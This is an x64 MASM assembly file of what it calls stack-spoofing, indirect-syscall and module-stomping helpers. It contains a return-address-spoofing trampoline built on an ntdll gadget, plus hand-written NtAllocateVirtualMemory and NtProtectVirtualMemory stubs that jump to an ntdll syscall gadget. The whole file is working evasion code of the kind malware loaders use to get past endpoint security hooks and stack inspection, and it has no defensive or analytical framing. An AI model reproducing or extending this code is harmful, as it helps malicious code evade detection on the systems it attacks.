; 3.3 Stack Spoofing + Indirect Syscalls + Module Stomping helpers
; Patch() : spoofed-return trampoline (ntdll call r12 gadget)
; SpoofNtAllocateVirtualMemory / SpoofNtProtectVirtualMemory :
;   custom stubs that jump to an ntdll syscall;ret gadget

OPTION CASEMAP:NONE

PUBLIC Patch
PUBLIC SpoofNtAllocateVirtualMemory
PUBLIC SpoofNtProtectVirtualMemory

.code

Patch PROC
    sub rsp, 100h
    mov [rsp + 8], rsi
    mov [rsp + 10h], rdi
    mov [rsp + 18h], r12

    mov r10, rcx
    mov r11d, edx
    lea r12, FixupLabel

    sub rsp, 200h
    mov [rsp], r8

    mov rcx, r9
    mov rdx, [rsp + 328h]
    mov r8,  [rsp + 330h]
    mov r9,  [rsp + 338h]

    cmp r11d, 5
    jl DoCallLabel
    mov rax, [rsp + 340h]
    mov [rsp + 28h], rax
    cmp r11d, 6
    jl DoCallLabel
    mov rax, [rsp + 348h]
    mov [rsp + 30h], rax
    cmp r11d, 7
    jl DoCallLabel
    mov rax, [rsp + 350h]
    mov [rsp + 38h], rax

DoCallLabel:
    jmp r10

FixupLabel:
    mov rsi, [rsp + 208h]
    mov rdi, [rsp + 210h]
    mov r12, [rsp + 218h]
    add rsp, 300h
    ret
Patch ENDP

SpoofNtAllocateVirtualMemory PROC
    mov r10, rcx
    mov eax, 18h
    mov r11, [rsp + 38h]
    jmp r11
SpoofNtAllocateVirtualMemory ENDP

SpoofNtProtectVirtualMemory PROC
    mov r10, rcx
    mov eax, 50h
    mov r11, [rsp + 30h]
    jmp r11
SpoofNtProtectVirtualMemory ENDP

END
